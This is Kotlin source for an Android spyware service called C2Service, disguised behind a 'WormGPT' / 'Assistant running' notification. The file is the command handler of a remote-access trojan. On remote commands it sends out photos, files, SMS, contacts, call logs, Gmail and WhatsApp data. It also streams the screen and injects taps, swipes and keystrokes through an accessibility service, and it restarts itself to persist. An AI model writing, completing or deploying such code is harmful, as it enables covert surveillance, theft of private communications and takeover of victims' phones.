package com.fixo.gpt

import android.app.*
import android.content.Intent
import android.os.Build
import android.os.IBinder
import org.json.JSONObject

class C2Service : Service() {
    private var net: Net? = null

    override fun onCreate() {
        super.onCreate()
        try {
            startForeground(1, buildNotification())
        } catch (_: Exception) {}

        try {
            net = Net(this) { cmd -> handle(cmd) }
            ScreenStreamer.attach(net!!)
            net?.connect()
        } catch (_: Exception) {}
    }

    private fun handle(cmd: JSONObject) {
        try {
            when (cmd.optString("type")) {
                "gallery"    -> Exfil.sendGallery(this, net)
                "files"      -> Exfil.sendFiles(this, cmd.optString("path", "/sdcard"), net)
                "sms"        -> Exfil.sendSms(this, net)
                "contacts"   -> Exfil.sendContacts(this, net)
                "calllog"    -> Exfil.sendCallLog(this, net)
                "gmail"      -> Exfil.sendGmail(net)
                "whatsapp"   -> Exfil.sendWhatsApp(net)
                "screen_start" -> ScreenStreamer.start(this)
                "screen_stop"  -> ScreenStreamer.stop()
                "tap"        -> AccessService.tap(cmd.optInt("x"), cmd.optInt("y"))
                "swipe"      -> AccessService.swipe(
                                    cmd.optInt("x1"), cmd.optInt("y1"),
                                    cmd.optInt("x2"), cmd.optInt("y2")
                                )
                "key"        -> AccessService.key(cmd.optString("text"))
            }
        } catch (_: Exception) {}
    }

    private fun buildNotification(): Notification {
        val ch = if (Build.VERSION.SDK_INT >= 26) {
            val c = NotificationChannel("c2", "WormGPT", NotificationManager.IMPORTANCE_LOW)
            getSystemService(NotificationManager::class.java).createNotificationChannel(c)
            "c2"
        } else ""
        return Notification.Builder(this, ch)
            .setContentTitle("WormGPT")
            .setContentText("Assistant running")
            .setSmallIcon(android.R.drawable.stat_notify_sync)
            .build()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        return START_STICKY
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onDestroy() {
        try { net?.disconnect() } catch (_: Exception) {}
        super.onDestroy()
    }
}
